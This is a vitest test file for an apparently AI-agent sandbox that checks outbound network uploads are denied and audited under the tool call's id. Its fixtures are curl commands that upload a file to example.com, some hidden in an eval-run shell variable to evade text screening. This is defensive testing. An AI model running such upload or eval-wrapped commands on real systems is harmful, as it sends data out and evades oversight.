import { afterEach, describe, expect, it, type TestContext } from "vitest";
import { existsSync, mkdtempSync, realpathSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { initializeRequiredPosixShell, runNativePosixShell } from "../../__tests__/support/native-sandbox.js";
import { cleanupTmpDir } from "../../__tests__/support/tmp-dir-teardown.js";
import { shellQuote } from "../../lib/shell-resolver.js";
import { isAsrtSandboxActive, resetAsrtSandbox, subscribeAsrtViolations } from "../asrt-sandbox.js";
import { startEgressDenyMonitor } from "../egress-deny-monitor.js";
import { liveEgressInvocationCount } from "../egress-invocations.js";
import type { SandboxEgressDenyAuditEntry } from "../egress-observation.js";
import { detectSandboxCapability } from "../sandbox-capability.js";

const CURL = "/usr/bin/curl";
const nativePlatform = process.platform === "darwin" || process.platform === "linux";

function requireNativeCase(context: TestContext): void {
  if (existsSync(CURL)) return;
  if (process.env.AVE_REQUIRE_SANDBOX_CASES === "1") throw new Error("Native egress checks require curl");
  context.skip("curl is unavailable");
}

let stopMonitor: (() => void) | undefined;
afterEach(async () => {
  stopMonitor?.();
  stopMonitor = undefined;
  if (isAsrtSandboxActive()) await resetAsrtSandbox();
});

async function startRelayWithMonitor(): Promise<SandboxEgressDenyAuditEntry[]> {
  const rows: SandboxEgressDenyAuditEntry[] = [];
  stopMonitor = await startEgressDenyMonitor({
    subscribe: subscribeAsrtViolations,
    emit: async (entry) => { if (entry.entryKind === "egress-deny") rows.push(entry); },
    capability: detectSandboxCapability,
  });
  await initializeRequiredPosixShell({}, async () => false);
  return rows;
}

describe.runIf(nativePlatform)("container egress refusal attribution", () => {
  for (const kind of ["direct", "literal shell", "opaque script"] as const) {
    it(`denies an actual ${kind} upload outside the host allowlist`, async (context) => {
      requireNativeCase(context);
      const cwd = realpathSync(mkdtempSync(join(tmpdir(), "egress-deny-upload-")));
      try {
        const payload = join(cwd, "upload.txt");
        writeFileSync(payload, "synthetic upload fixture\n");
        const rows = await startRelayWithMonitor();
        const upload = `${CURL} -q --noproxy '' -sS --fail --max-time 10 --upload-file ${shellQuote(payload)} --output /dev/null http://example.com/upload`;
        const script = join(cwd, "upload.sh");
        writeFileSync(script, `uploader=${shellQuote(upload)}\neval "$uploader"\n`);
        const invocation = kind === "direct" ? upload : kind === "literal shell"
          ? `/bin/sh -c ${shellQuote(upload)}`
          : `/bin/sh ${shellQuote(script)}`;
        const command = `${invocation}; printf '\\nupload-exit=%s\\n' "$?"`;
        const toolUseId = `toolu_native_upload_${kind.replaceAll(" ", "_")}`;
        const before = liveEgressInvocationCount();
        // Execute directly through the confined transport: no command-text permission screen supplies this denial.
        const result = await runNativePosixShell({ command, cwd, toolUseId });
        expect(result.output).toMatch(/upload-exit=[1-9]\d*\b/);
        expect(result.output).toContain("<sandbox_violations>");
        expect(result.output).toMatch(/deny network-outbound example\.com:80 \(/);
        const row = rows.find(entry => entry.deny.host === "example.com");
        expect(row, JSON.stringify(rows)).toBeDefined();
        expect(row!.invocation).toEqual({ kind: "shell", toolName: "bash", toolUseId });
        expect(row!.sandbox.events).toEqual([{ type: "egress_attempted", blocked: true, target: "example.com:80" }]);
        expect(liveEgressInvocationCount()).toBe(before);
      } finally {
        await cleanupTmpDir(cwd);
      }
    }, 60_000);
  }

  it("audits a Bash call's refused host under its toolUseId and annotates the output", async (context) => {
    requireNativeCase(context);
    const cwd = realpathSync(mkdtempSync(join(tmpdir(), "egress-deny-bash-")));
    try {
      const rows = await startRelayWithMonitor();
      const command = `${CURL} -sS -m 10 -o /dev/null http://example.com/ ; echo curl-done`;
      const before = liveEgressInvocationCount();
      const result = await runNativePosixShell({ command, cwd, toolUseId: "toolu_native_fixture" });
      expect(result.output).toContain("curl-done");
      expect(result.output).toContain("<sandbox_violations>");
      expect(result.output).toMatch(/deny network-outbound example\.com:80 \(/);
      const row = rows.find((entry) => entry.deny.host === "example.com");
      expect(row, JSON.stringify(rows)).toBeDefined();
      expect(row!.invocation).toEqual({ kind: "shell", toolName: "bash", toolUseId: "toolu_native_fixture" });
      expect(row!.sandbox.events).toEqual([{ type: "egress_attempted", blocked: true, target: "example.com:80" }]);
      // The token was released with the process.
      expect(liveEgressInvocationCount()).toBe(before);
    } finally {
      await cleanupTmpDir(cwd);
    }
  }, 60_000);

});
